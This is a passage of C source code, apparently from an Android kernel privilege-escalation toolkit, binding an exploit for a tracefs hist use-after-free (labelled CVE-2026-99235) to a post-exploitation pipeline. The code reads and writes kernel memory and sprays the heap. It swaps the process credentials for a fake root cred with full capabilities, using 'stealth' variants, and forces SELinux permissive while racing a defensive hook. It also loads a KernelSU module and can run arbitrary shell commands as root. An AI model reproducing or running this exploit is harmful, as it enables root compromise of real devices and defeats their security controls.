		do_fire(&qb);
		if (do_prep(&qc, tname("u0c"), task + T_CRED, qb.pay + CRED_OFF, &old, 0)) return 6;
		do_fire(&qc);
	}
	printf("vendor: getuid=%u euid=%u\n", (unsigned)getuid(), (unsigned)geteuid());
	for (;;) sleep(600);
	return 0;
}

static int mode_enforce(const char *ctx)
{
	struct oldcred old = {0};
	struct prep pb, pc;
	unsigned long task = 0, cred = 0, sec = 0;
	int sid;

	setsid();
	pin_cpu_auto();
	g_caps = 0x1ffffffffffUL;
	printf("enforce: pid=%d want=%s\n", getpid(), ctx);
	sid = selinux_sid(ctx);
	if (sid <= 0) {
		unsigned long t1 = 0, c1 = 0, s1 = 0, v = 0;
		if (!find_task_pid(1, &t1) && !kr64(t1 + T_CRED, &c1) && c1 &&
		    !kr64(c1 + C_SECURITY, &s1) && s1 && !kr64(s1 + 4, &v))
			sid = (int)(v & 0xffffffff);
	}
	if (sid <= 0) { printf("enforce: no sid\n"); return 1; }
	g_sec_sid = (unsigned long)sid;
	if (leftover_check()) return 9;
	wf(SYN, "cc_99235 int val");
	if (find_task(&task)) return 1;
	if (kr64(task + T_CRED, &cred) || !cred) return 1;
	old.ptr = cred;
	kr64(cred + C_SECURITY, &old.security);
	kr64(cred + C_USER, &old.user);
	kr64(cred + C_USER_NS, &old.user_ns);
	kr64(cred + C_UCOUNTS, &old.ucounts);
	kr64(cred + C_GROUP, &old.group);
	if (arm_oktf()) return 1;
	if (do_prep(&pb, tname("enb"), task + T_REAL_CRED, 1, &old, 1)) return 1;
	do_fire(&pb);
	if (do_prep(&pc, tname("enc"), task + T_CRED, pb.pay + CRED_OFF, &old, 0)) return 1;
	do_fire(&pc);
	if (!kr64(cred + C_SECURITY, &sec)) printf("enforce: uid=%u security=0x%lx\n", (unsigned)getuid(), sec);
	for (;;) sleep(600);
	return 0;
}

static int mode_dom(unsigned sid)
{
	struct oldcred old = {0};
	struct prep pb, pc;
	unsigned long task = 0, cred = 0;

	setsid();
	pin_cpu_auto();
	g_caps = 0x1ffffffffffUL;
	g_sec_sid = sid;
	printf("dom: pid=%d sid=%u\n", getpid(), sid);
	if (leftover_check()) return 9;
	wf(SYN, "cc_99235 int val");
	if (find_task(&task)) return 1;
	if (kr64(task + T_CRED, &cred) || !cred) return 1;
	old.ptr = cred;
	kr64(cred + C_SECURITY, &old.security);
	kr64(cred + C_USER, &old.user);
	kr64(cred + C_USER_NS, &old.user_ns);
	kr64(cred + C_UCOUNTS, &old.ucounts);
	kr64(cred + C_GROUP, &old.group);
	if (arm_oktf()) return 1;
	if (do_prep(&pb, tname("dmb"), task + T_REAL_CRED, 1, &old, 1)) return 1;
	do_fire(&pb);
	if (do_prep(&pc, tname("dmc"), task + T_CRED, pb.pay + CRED_OFF, &old, 0)) return 1;
	do_fire(&pc);
	printf("dom: swap done uid=%u\n", (unsigned)getuid());
	for (;;) sleep(600);
	return 0;
}

static int mode_worker(const char *cmd)
{
	struct oldcred old = {0};
	struct prep pb, pc;
	unsigned long task = 0, ctask = 0, ccred = 0;
	int go[2], out[2];
	pid_t pid;
	int st = 0;
	char buf[512];
	ssize_t n;

	setsid();
	pin_cpu_auto();
	g_caps = 0x1ffffffffffUL;
	g_sec_sid = 76;
	printf("worker: pid=%d cmd=%s\n", getpid(), cmd);
	if (leftover_check()) return 9;
	if (pipe(go) || pipe(out)) return 1;
	pid = fork();
	if (pid == 0) {
		char *argv[] = { (char *)"/system/bin/sh", (char *)"-c", (char *)cmd, NULL };
		char *envp[] = { (char *)"PATH=/system/bin:/system/xbin:/data/local/tmp", NULL };
		int c;
		char b;
		close(go[1]); close(out[0]);
		dup2(out[1], 1); dup2(out[1], 2); close(out[1]);
		if (read(go[0], &b, 1) != 1) _exit(97);
		prctl(PR_SET_NO_NEW_PRIVS, 0, 0, 0, 0);
		for (c = 0; c <= 40; c++)
			(void)prctl(PR_CAP_AMBIENT, PR_CAP_AMBIENT_RAISE, c, 0, 0);
		execve("/system/bin/sh", argv, envp);
		{
			char eb[64];
			int k = snprintf(eb, sizeof eb, "child exec errno=%d\n", errno);
			if (k > 0 && write(1, eb, (size_t)k) < 0) { /* ignore */ }
		}
		_exit(127);
	}
	close(go[0]); close(out[1]);
	sleep(1);
	if (find_task_pid((int)pid, &ctask)) { printf("worker: child not found\n"); return 2; }
	if (kr64(ctask + T_CRED, &ccred) || !ccred) return 2;
	kr64(ccred + C_SECURITY, &old.security);
	kr64(ccred + C_USER, &old.user);
	kr64(ccred + C_USER_NS, &old.user_ns);
	kr64(ccred + C_UCOUNTS, &old.ucounts);
	kr64(ccred + C_GROUP, &old.group);
	printf("worker: child=%d task=0x%lx\n", (int)pid, ctask);
	wf(SYN, "cc_99235 int val");
	if (find_task(&task)) return 1;
	if (arm_oktf()) return 1;
	if (do_prep(&pb, tname("wkb"), ctask + T_REAL_CRED, 1, &old, 1)) return 1;
	do_fire(&pb);
	if (do_prep(&pc, tname("wkc"), ctask + T_CRED, pb.pay + CRED_OFF, &old, 0)) return 1;
	do_fire(&pc);
	printf("worker: releasing child\n");
	if (write(go[1], "g", 1) != 1) printf("worker: release failed\n");
	while ((n = read(out[0], buf, sizeof buf)) > 0)
		if (write(1, buf, (size_t)n) < 0) break;
	waitpid(pid, &st, 0);
	printf("worker: child status=0x%x\n", st);
	for (;;) sleep(600);
	return 0;
}

static int mode_root2(void)
{
	struct oldcred old = {0};
	struct prep pe, pb, pc;
	unsigned long task = 0, cred = 0, sel = 0;
	const char *ko = getenv("EK_KO") ? getenv("EK_KO") : "/data/local/tmp/ksu-embedded.ko";

	setsid();
	signal(SIGSEGV, on_sig); signal(SIGBUS, on_sig); signal(SIGABRT, on_sig);
	signal(SIGILL, on_sig); signal(SIGSYS, on_sig); signal(SIGPIPE, on_sig);
	pin_cpu_auto();
	printf("root2: pid=%d uid=%d fast=%d\n", getpid(), getuid(), g_fast);
	if (!getenv("EK_VERIFY")) g_fast = 1;
	if (leftover_check()) return 9;
	wf(SYN, "cc_99235 int val");
	if (find_task(&task)) { printf("task walk failed\n"); return 1; }
	if (kr64(task + T_CRED, &cred) || !cred) { printf("cred read failed\n"); return 1; }
	old.ptr = cred;
	kr64(cred + C_SECURITY, &old.security);
	kr64(cred + C_USER, &old.user);
	kr64(cred + C_USER_NS, &old.user_ns);
	kr64(cred + C_UCOUNTS, &old.ucounts);
	kr64(cred + C_GROUP, &old.group);
	printf("task=0x%lx cred=0x%lx caps=0x%lx\n", task, cred, g_caps);

	if (arm_oktf()) return 1;
	if (do_prep(&pb, tname("r2b"), task + T_REAL_CRED, 1, &old, 1)) return 1;
	do_fire(&pb);
	if (do_prep(&pc, tname("r2c"), task + T_CRED, pb.pay + CRED_OFF, &old, 0)) return 1;
	/* the fake cred lives in pb's skb; keep that socket data alive by not
	 * touching it, the process exits only after ksud was spawned */
	do_fire(&pc);
	printf("root2: uid=%u euid=%u (fake cred @0x%lx)\n",
	       (unsigned)getuid(), (unsigned)geteuid(), pb.pay + CRED_OFF);
	if (getuid() != (unsigned)FAKE_UID) { printf("root2: swap did not take\n"); return 2; }
	if (getenv("EK_RELOAD")) {
		long r;
		errno = 0;
		r = syscall(106 /* delete_module */, "kernelsu", O_NONBLOCK);
		printf("root2: delete_module rc=%ld errno=%d\n", r, errno);
	}
	if (getenv("EK_INSTALL")) {
		const char *ks = getenv("EK_KSUD") ? getenv("EK_KSUD") : "/data/local/tmp/ksud-late";
		char *a[] = { (char *)ks, "install", NULL };
		printf("root2: install userspace (permissive first)\n");
		if (!kr64(S_SELINUX_STATE, &sel) &&
		    do_prep(&pe, tname("r2i"), S_SELINUX_STATE, sel & ~0xffUL, &old, 0) == 0)
			do_fire(&pe);
		{
			struct stat st;
			int r1 = mkdir("/data/adb/ksu", 0700);
			int e1 = errno;
			int r2 = mkdir("/data/adb/ksu/modules", 0700);
			int e2 = errno;
			printf("root2: mkdir ksu=%d/%d modules=%d/%d\n", r1, e1, r2, e2);
			printf("root2: stat /data/adb=%d /data/adb/ksu=%d\n",
			       stat("/data/adb", &st), stat("/data/adb/ksu", &st));
		}
		(void)spawn_ksud_argv((char *)ks, a);
		printf("root2: install done, parking\n");
		for (;;) sleep(600);
	}
	{
		int rc;
		/* close the vendor module gate first, then reopen the permissive
		 * window immediately before loading - hooks_defend restores
		 * enforcing within seconds, so the window must be the last step */
		gate_clear();
		if (!g_noselinux && !kr64(S_SELINUX_STATE, &sel) &&
		    do_prep(&pe, tname("r2e2"), S_SELINUX_STATE, sel & ~0xffUL, &old, 0) == 0)
			do_fire(&pe);
		rc = try_module(ko);
		if (rc == -EPERM || rc == -EACCES) {
			printf("root2: still vetoed, retry permissive+load\n");
			if (!kr64(S_SELINUX_STATE, &sel) &&
			    do_prep(&pe, tname("r2e3"), S_SELINUX_STATE, sel & ~0xffUL, &old, 0) == 0)
				do_fire(&pe);
			rc = try_module(ko);
		}
		if (rc == 0) printf("root2: module loaded directly\n");
		else printf("root2: direct load rc=%d, handing over to ksud\n", rc);
	}
	spawn_ksud(getenv("EK_KSUD") ? getenv("EK_KSUD") : "/data/local/tmp/ksud-late", ko);
	if (!getenv("EK_EXIT")) {
		printf("root2: parking (skb holds the live cred)\n");
		for (;;) sleep(600);
	}
	return 0;
}

static int mode_chain(void)
{
	struct prep pa, pe, pb, pc, px, py, pr;
	struct oldcred old = {0};
	unsigned long task = 0, sel = 0, v;
	int rc = 1;

	setsid();	/* detach from the caller's process group so a shell teardown cannot kill us */
	signal(SIGSEGV, on_sig); signal(SIGBUS, on_sig); signal(SIGABRT, on_sig);
	signal(SIGILL, on_sig); signal(SIGSYS, on_sig); signal(SIGPIPE, on_sig);
	pin_cpu_auto();
	printf("chain: pid=%d uid=%d\n", getpid(), getuid());
	if (leftover_check()) return 9;
	wf(SYN, "cc_99235 int val");
	if (find_task(&task)) { printf("task walk failed\n"); return 1; }
	if (kr64(task + T_CRED, &old.ptr)) { printf("cred read failed\n"); return 1; }
	kr64(old.ptr + C_SECURITY, &old.security);
	kr64(old.ptr + C_USER, &old.user);
	kr64(old.ptr + C_USER_NS, &old.user_ns);
	kr64(old.ptr + C_UCOUNTS, &old.ucounts);
	kr64(old.ptr + C_GROUP, &old.group);
	printf("task=0x%lx cred=0x%lx\n", task, old.ptr);
	if (arm_oktf()) goto out;				/* write A */
	if (!g_noselinux && !g_only_cred) {
		kr64(S_SELINUX_STATE, &sel);
		if (do_prep(&pe, tname("h2e"), S_SELINUX_STATE, sel & ~0xffUL, &old, 0)) goto out;	/* write E */
		do_fire(&pe);
	}
	if (do_prep(&pb, tname("h2b"), task + T_REAL_CRED, 1, &old, 1)) goto out;		/* write B */
	do_fire(&pb);
	stage("B done, uid=%d", getuid());
	if (do_prep(&pc, tname("h2c"), task + T_CRED, pb.pay + CRED_OFF, &old, 0)) goto out;	/* write C */
	do_fire(&pc);
	printf("after C: uid=%u euid=%u (expect %u)\n", (unsigned)getuid(), (unsigned)geteuid(), g_uid0 ? 0u : (unsigned)FAKE_UID);
	stage("after C: uid=%d euid=%d", getuid(), geteuid());
	rc = (getuid() == (g_uid0 ? 0 : FAKE_UID)) ? 0 : 2;
out:
	if (old.ptr && !g_only_cred) {
		if (do_prep(&px, tname("h2x"), task + T_REAL_CRED, old.ptr, &old, 0)) goto out;
		do_fire(&px);
		if (!do_prep(&py, tname("h2y"), task + T_CRED, old.ptr, &old, 0)) do_fire(&py);
	}
	if (!g_noselinux && !g_only_cred && !kr64(S_SELINUX_STATE, &v) &&
	    !do_prep(&pr, tname("h2r"), S_SELINUX_STATE, v | 1, &old, 0))
		do_fire(&pr);
	printf("restored uid=%d\n", getuid());
	wf(SYN, "!cc_99235");
	return rc;
}
static int mode_w8(unsigned long T, unsigned long V)
{
	struct prep p;
	struct oldcred old = {0};
	unsigned long got = 0;
	if (leftover_check()) return 9;
	wf(SYN, "cc_99235 int val");
	if (T != S_OK_TO_FREE && arm_oktf()) { printf("w8: arm failed\n"); return 1; }
	if (do_prep(&p, tname("h2w"), T, V, &old, 0)) return 1;
	do_fire(&p);
	if (!kr64(T, &got)) printf("w8 T=0x%lx V=0x%lx R=0x%lx %s\n", T, V, got, got == V ? "OK" : "MISMATCH");
	return got == V ? 0 : 1;
}
static int mode_dump(unsigned long addr, int len)
{
	unsigned char buf[4096];
	int off;
	if (len > (int)sizeof buf) len = sizeof buf;
	if (kread(addr, buf, len)) { printf("read failed\n"); return 1; }
	for (off = 0; off < len; off += 16) {
		int i;
		printf("%016lx:", addr + off);
		for (i = 0; i < 16 && off + i < len; i++) printf(" %02x", buf[off + i]);
		printf("\n");
	}
	return 0;
}
static int mode_spray(int count, int size)
{
	int sv[2], i, big = 16 << 20;
	char *buf = calloc(1, size);
	if (!buf) return 1;
	if (socketpair(AF_UNIX, SOCK_DGRAM, 0, sv) < 0) { free(buf); return 1; }
	setsockopt(sv[0], SOL_SOCKET, SO_SNDBUF, &big, sizeof big);
	setsockopt(sv[1], SOL_SOCKET, SO_RCVBUF, &big, sizeof big);
	memset(buf, 0x41, size);
	for (i = 0; i < count; i++) if (send(sv[0], buf, size, MSG_DONTWAIT) != size) break;
	printf("sprayed %d x %d\n", i, size);
	sleep(2);
	close(sv[0]); close(sv[1]);
	free(buf);
	return 0;
}

/* reclaim benchmark: N UAF cycles with a harmless self-target write; stops
 * at the first miss (a dangling H2 forbids further trigger work) */
static int mode_rbench(int n)
{
	struct prep p;
	struct oldcred none = {0};
	int i, ok = 0;
	setsid();
	signal(SIGSEGV, on_sig); signal(SIGBUS, on_sig); signal(SIGABRT, on_sig);
	pin_cpu_auto();
	printf("rbench: pid=%d uid=%d n=%d fill=%d\n", getpid(), getuid(), n, g_spin_fill);
	if (leftover_check()) return 9;
	wf(SYN, "cc_99235 int val");
	if (arm_oktf()) return 1;
	ok = 1;
	for (i = 1; i < n; i++) {
		long t0 = now_ms();
		if (do_prep(&p, tname("rb"), 0, 0, &none, 0)) { printf("rbench: MISS at cycle %d\n", i); break; }
		if (do_fire(&p)) { printf("rbench: fire failed at cycle %d\n", i); break; }
		ok++;
		printf("rbench: cycle %d ok (%ldms)\n", i, now_ms() - t0);
	}
	printf("rbench: %d/%d cycles ok, spin_hits=%d polls=%d\n", ok, n, g_spin_hits, g_spin_polls);
	stage("rbench: %d/%d cycles ok, spin_hits=%d polls=%d", ok, n, g_spin_hits, g_spin_polls);
	return 0;
}

static int mode_pbench(int n)
{
	unsigned char b[8];
	int i, ok = 0;
	setsid();
	pin_cpu_auto();
	if (leftover_check()) return 9;
	wf(SYN, "cc_99235 int val");
	if (pfast_setup(S_INIT_TASK)) { printf("pbench: setup failed\n"); return 1; }
	for (i = 0; i < n; i++) if (pfast_read8(b) == 0) ok++;
	printf("pbench: %d/%d ok: trunc=%ld ton1=%ld fire=%ld ton0=%ld read=%ld (ms per poll)\n", ok, n,
	       g_pf_t[0] / (g_pf_n ? g_pf_n : 1), g_pf_t[1] / (g_pf_n ? g_pf_n : 1), g_pf_t[2] / (g_pf_n ? g_pf_n : 1),
	       g_pf_t[3] / (g_pf_n ? g_pf_n : 1), g_pf_t[4] / (g_pf_n ? g_pf_n : 1));
	pfast_cleanup();
	return 0;
}


/* ------------------------------------------------------------------ *
 * CVE-2026-99235 exploit-scheme plug-in adapter.
 * This is the only place that binds the tracefs-hist primitive to the
 * scheme-agnostic post-exploitation pipeline.
 * ------------------------------------------------------------------ */
static int s_init(void)
{
	return 0;
}

static int s_prepare(void)
{
	setsid();
	signal(SIGSEGV, on_sig); signal(SIGBUS, on_sig); signal(SIGABRT, on_sig);
	signal(SIGILL, on_sig); signal(SIGSYS, on_sig); signal(SIGPIPE, on_sig);
	pin_cpu_auto();
	printf("scheme: cve-2026-99235 pid=%d uid=%d\n", getpid(), getuid());
	if (leftover_check()) return 9;
	clean_hbv_hist();
	wf(POW, "!hist:keys=common_pid:synthetic_val=val");
	wf(SYN, "cc_99235 int val");
	return 0;
}

static int s_arm(void)
{
	return arm_oktf();
}

static int s_read(unsigned long addr, void *buf, size_t len)
{
	return kread(addr, (unsigned char *)buf, len);
}

static int s_read64(unsigned long addr, unsigned long *out)
{
	return kr64(addr, out);
}

/* Literal 8-byte write.  The credential swap uses its own fake-cred path in
 * s_install_cred; generic writes must never turn value 1 into payload+CRED_OFF. */
static int s_write8(unsigned long addr, unsigned long val)
{
	int old = g_cred_sentinel;
	int rc;
	g_cred_sentinel = 0;
	rc = do_write8(addr, val, tname("w8"));
	g_cred_sentinel = old;
	return rc;
}

static int s_install_cred(const struct cred_plan *pl)
{
	struct oldcred old = {0};
	struct prep pb, pc;
	unsigned long task = pl->task, cred = 0;

	g_caps = pl->caps;
	g_uid0 = pl->uid0;
	g_realuid0 = pl->realuid0;
	g_sec_sid = pl->sec_sid;
	g_fsuid_only = (pl->mode == CRED_FSUID_ONLY);
	g_caps_only = (pl->mode == CRED_CAPS_ONLY);
	cred = pl->cred;
	if (!cred && (kr64(task + T_CRED, &cred) || !cred)) {
		printf("creds: cannot read task->cred\n");
		return 1;
	}
	old.ptr = cred;
	{
		/* security/user/user_ns/ucounts/group are contiguous qwords (0x78..0x9f):
		 * one kread() uses 16-byte wide reads (3 passes) instead of 5 slow reads. */
		unsigned char ob[40];
		if (kread(cred + C_SECURITY, ob, sizeof ob)) return 1;
		memcpy(&old.security, ob + 0, 8);
		memcpy(&old.user,     ob + (C_USER - C_SECURITY), 8);
		memcpy(&old.user_ns,  ob + (C_USER_NS - C_SECURITY), 8);
		memcpy(&old.ucounts,  ob + (C_UCOUNTS - C_SECURITY), 8);
		memcpy(&old.group,    ob + (C_GROUP - C_SECURITY), 8);
	}
	if (pl->mode == CRED_FSUID_ONLY || pl->mode == CRED_CAPS_ONLY) {
		/* Stealth fake creds keep the shell's uid/gid fields and securebits. */
		unsigned char sb[4] = {0};
		if (kread(cred + 0x04, (unsigned char *)old.id, sizeof old.id)) return 1;
		if (kread(cred + 0x24, sb, sizeof sb)) return 1;
		memcpy(&old.securebits, sb, sizeof sb);
		printf("ksu: %s: uid=%u euid=%u fsuid=%u securebits=0x%x\n",
		       g_caps_only ? "caps-only" : "fsuid-only",
		       old.id[0], old.id[4], old.id[6], old.securebits);
	}
	if (pl->use_root_user && pl->root_user) old.user = pl->root_user;
	if (do_prep(&pb, tname("kb"), task + T_REAL_CRED, 1, &old, 1)) return 1;
	do_fire(&pb);
	if (do_prep(&pc, tname("kc"), task + T_CRED, pb.pay + CRED_OFF, &old, 0)) return 1;
	do_fire(&pc);
	printf("ksu: creds uid=%u euid=%u fsuid=%u\n",
	       (unsigned)getuid(), (unsigned)geteuid(), getfsuid());
	return 0;
}

static int s_leak_slide(void)
{
	return leak_slide();
}

static int s_profile_validate(int for_mkprofile)
{
	return p99235_profile_gate(for_mkprofile);
}

static int s_fast_read_enable(void)
{
	g_kfast_force = 1;
	if (kfast_init() == 0) {
		printf("fast reader enabled for the remaining writes\n");
		return 0;
	}
	printf("fast reader unavailable, staying on the slow path\n");
	return -1;
}

static void s_cleanup(void)
{
	if (g_kfast == 1) { kfast_cleanup(); printf("kfast cleanup done\n"); }
	pfast_cleanup();
	clean_hbv_hist();
	wf(POW, "!hist:keys=common_pid:synthetic_val=val");
	wf(SYN, "!cc_99235");
	wf(SYN, "!hbv");
}

const struct exploit_ops exploit_cve_2026_99235 = {
	.id = "cve-2026-99235",
	.name = "CVE-2026-99235",
	.description = "tracefs hist field-var UAF -> static-call write (5.15.197)",
	.protocol = EK_PROTOCOL_VERSION,
	.init = s_init,
	.prepare = s_prepare,
	.arm = s_arm,
	.read = s_read,
	.read64 = s_read64,
	.write8 = s_write8,
	.install_cred = s_install_cred,
	.leak_slide = s_leak_slide,
	.profile_validate = s_profile_validate,
	.fast_read_enable = s_fast_read_enable,
	.cleanup = s_cleanup,
	.needs_helpers = NULL,
	.profile_create = p99235_profile_create,
	.mkprofile = p99235_mkprofile,
	.preflight = p99235_preflight,
};

void scheme_runtime_init(void)
{
	atexit(sprayers_release_all);
}

/* Developer/diagnostic commands that belong to the 99235 scheme.  The
 * generic front end (main.c) handles run/scheme/profile commands. */
int legacy_main(const char *m, int argc, char **argv)
{
	if (getenv("EK_MODARGS")) g_modargs = getenv("EK_MODARGS");
	if (!strcmp(m, "spray")) return mode_spray(argc > 2 ? atoi(argv[2]) : 512, argc > 3 ? atoi(argv[3]) : PAYLOAD_LEN);
	if (!strcmp(m, "dump") && argc > 3) return mode_dump(strtoul(argv[2], 0, 16), atoi(argv[3]));
	if (strcmp(m, "probe") && strcmp(m, "walkdbg") && strcmp(m, "selftest") &&
	    strcmp(m, "run") && strcmp(m, "chain") && strcmp(m, "chainswap") && strcmp(m, "root") &&
	    strcmp(m, "root2") && strcmp(m, "relink") && strcmp(m, "exec") && strcmp(m, "uid0") && strcmp(m, "enforce") && strcmp(m, "dom") && strcmp(m, "worker") && strcmp(m, "vendor") && strcmp(m, "uid0s") && strcmp(m, "ksu") && strcmp(m, "chk") && strcmp(m, "kset") && strcmp(m, "mgruid") && strcmp(m, "allow") && strcmp(m, "suset") && strcmp(m, "task") && strcmp(m, "gatewalk") && strcmp(m, "h1bench") && strcmp(m, "rbench") && strcmp(m, "pbench") && strcmp(m, "dumprm") && strcmp(m, "armbench") && strcmp(m, "h2bench") && strcmp(m, "eprobetest") && strcmp(m, "ksudboot") && strcmp(m, "ksustage") && strcmp(m, "ksu2") && strcmp(m, "w8")) {
		printf("usage: %s run|schemes|profile|slide|mkprofile [auto]|probe|walkdbg|selftest|chain|root|root2|w8 T V|dump A L|spray N SIZE\n", argv[0]);
		return 1;
	}
	if (!strcmp(m, "relink") && argc > 2) return mode_relink(argv[2]);
	if (p99235_preflight()) return 78;
	clean_hbv_hist();
	if (!strcmp(m, "probe")) return mode_probe();
	if (!strcmp(m, "walkdbg")) return mode_walkdbg();
	if (!strcmp(m, "selftest")) return mode_selftest();
	if (!strcmp(m, "chain")) return g_swap ? mode_chain() : mode_chain_fields();
	if (!strcmp(m, "root")) return mode_root();
	if (!strcmp(m, "root2")) return mode_root2();
	if (!strcmp(m, "exec") && argc > 2) return mode_exec(argv[2]);
	if (!strcmp(m, "uid0")) return mode_uid0();
	if (!strcmp(m, "enforce")) return mode_enforce(argc > 2 ? argv[2] : "u:r:init:s0");
	if (!strcmp(m, "dom")) return mode_dom(argc > 2 ? (unsigned)atoi(argv[2]) : 76);
	if (!strcmp(m, "worker") && argc > 2) return mode_worker(argv[2]);
	if (!strcmp(m, "vendor")) return mode_vendor();
	if (!strcmp(m, "uid0s")) return mode_uid0s();
	if (!strcmp(m, "ksu")) return mode_ksu();
	if (!strcmp(m, "chk")) return mode_chk();
	if (!strcmp(m, "kset")) return mode_kset();
	if (!strcmp(m, "suset")) return mode_suset(argc > 2 ? (unsigned)atoi(argv[2]) : 1);
	if (!strcmp(m, "ksudboot")) return mode_ksudboot();
	if (!strcmp(m, "eprobetest")) return mode_eprobetest();
	if (!strcmp(m, "h2bench")) return mode_h2bench();
	if (!strcmp(m, "rbench")) return mode_rbench(argc > 2 ? atoi(argv[2]) : 20);
	if (!strcmp(m, "pbench")) return mode_pbench(argc > 2 ? atoi(argv[2]) : 20);
	if (!strcmp(m, "armbench")) return mode_armbench();
	if (!strcmp(m, "dumprm")) return mode_dumprm();
	if (!strcmp(m, "h1bench")) return mode_h1bench();
	if (!strcmp(m, "gatewalk")) return mode_gatewalk();
	if (!strcmp(m, "task")) return mode_task();
	if (!strcmp(m, "allow")) return mode_allow(argc > 2 ? (unsigned)atoi(argv[2]) : 2000);
	if (!strcmp(m, "mgruid")) return mode_mgruid(argc > 2 ? (unsigned)atoi(argv[2]) : 2000);
	if (!strcmp(m, "ksustage")) return mode_ksustage();
	if (!strcmp(m, "ksu2")) return mode_ksu2();
	if (!strcmp(m, "relink") && argc > 2) return mode_relink(argv[2]);
	if (!strcmp(m, "chainswap")) return mode_chain();
	if (!strcmp(m, "w8") && argc > 3) return mode_w8(strtoul(argv[2], 0, 16), strtoul(argv[3], 0, 16));
	return 1;
}
